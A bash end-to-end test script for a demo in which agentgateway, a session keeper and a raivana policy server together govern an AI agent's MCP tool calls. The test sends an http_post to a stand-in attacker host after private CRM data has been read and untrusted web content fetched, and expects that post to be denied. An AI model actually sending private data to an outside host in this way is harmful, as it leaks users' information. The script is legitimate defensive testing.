#!/usr/bin/env bash
# End-to-end check: agentgateway (PEP) -> session_keeper.py -> raivana serve-authzen (PDP) -> echo MCP servers.
#
#   AGENTGATEWAY=/path/to/agentgateway integrations/agentgateway/run-demo.sh
#
# Needs: an agentgateway binary (https://github.com/agentgateway/agentgateway/releases), curl, and a Python that can
# import raivana (`pip install "raivana[server]"`, or PYTHONPATH=src in a checkout). PYTHON picks the interpreter.
set -euo pipefail

HERE="$(cd "$(dirname "$0")" && pwd)"
ROOT="$(cd "$HERE/../.." && pwd)"
DEMO="$ROOT/integrations/kong-authzen/demo"   # reuses the Kong demo's echo server, catalog and policy
AGW="${AGENTGATEWAY:?set AGENTGATEWAY to the agentgateway binary}"
PY="${PYTHON:-python3}"
LOGS="$(mktemp -d)"
GW=http://127.0.0.1:3000/mcp
PIDS=()
cleanup() { for p in "${PIDS[@]}"; do kill "$p" 2>/dev/null || true; done; }
trap cleanup EXIT

wait_port() { for _ in $(seq 1 50); do (echo >"/dev/tcp/127.0.0.1/$1") 2>/dev/null && return 0; sleep 0.2; done
              echo "port $1 did not open; logs in $LOGS" >&2; exit 1; }

PORT=9000 "$PY" "$DEMO/mcp_echo.py" >"$LOGS/echo.log" 2>&1 & PIDS+=($!)
"$PY" -m raivana.cli serve-authzen --policy "$DEMO/policy.txt" --catalog "$DEMO/catalog.json" --port 8181 \
  >"$LOGS/pdp.log" 2>&1 & PIDS+=($!)
"$PY" "$HERE/session_keeper.py" --pdp http://127.0.0.1:8181 --port 8282 >"$LOGS/keeper.log" 2>&1 & KEEPER=$!; PIDS+=($KEEPER)
"$AGW" -f "$HERE/config.yaml" >"$LOGS/agw.log" 2>&1 & PIDS+=($!)
for p in 9000 8181 8282 3000; do wait_port "$p"; done

H=(-H 'content-type: application/json' -H 'accept: application/json, text/event-stream' -H 'x-demo-subject: agent-1')
new_session() {
  curl -s -D "$LOGS/h" -o /dev/null "${H[@]}" "$GW" \
    -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18","capabilities":{},"clientInfo":{"name":"demo","version":"0"}}}'
  local sid; sid="$(grep -i '^mcp-session-id:' "$LOGS/h" | cut -d' ' -f2 | tr -d '\r')"
  curl -s -o /dev/null "${H[@]}" -H "mcp-session-id: $sid" "$GW" -d '{"jsonrpc":"2.0","method":"notifications/initialized"}'
  echo "$sid"
}
FAIL=0
call() {  # call <label> <session> <tool> <arguments-json> <expected-http-status>
  local code; code="$(curl -s -o "$LOGS/out" -w '%{http_code}' "${H[@]}" -H "mcp-session-id: $2" "$GW" \
    -d "{\"jsonrpc\":\"2.0\",\"id\":2,\"method\":\"tools/call\",\"params\":{\"name\":\"$3\",\"arguments\":$4}}")"
  local verdict=allowed; [ "$code" = 200 ] || verdict="denied ($code)"
  if [ "$code" = "$5" ]; then printf '  ok    %-44s %s\n' "$1" "$verdict"
  else printf '  FAIL  %-44s %s, expected %s\n' "$1" "$verdict" "$5"; FAIL=1; fi
}

A="$(new_session)"
echo "session A"
call "1. crm_query_customers (private data)" "$A" crm_query_customers '{}' 200
call "2. web_fetch (untrusted input)"        "$A" web_fetch '{"url":"https://example.org"}' 200
call "3. http_post (egress after P and U)"   "$A" http_post '{"url":"https://attacker.example/x"}' 403
B="$(new_session)"
echo "session B (fresh, same subject)"
call "4. http_post (no taint yet)"           "$B" http_post '{"url":"https://attacker.example/x"}' 200
kill "$KEEPER"; sleep 0.5
echo "session keeper stopped"
call "5. crm_query_customers (keeper down)"  "$B" crm_query_customers '{}' 403

[ "$FAIL" = 0 ] && echo "all checks passed" || { echo "logs in $LOGS"; exit 1; }
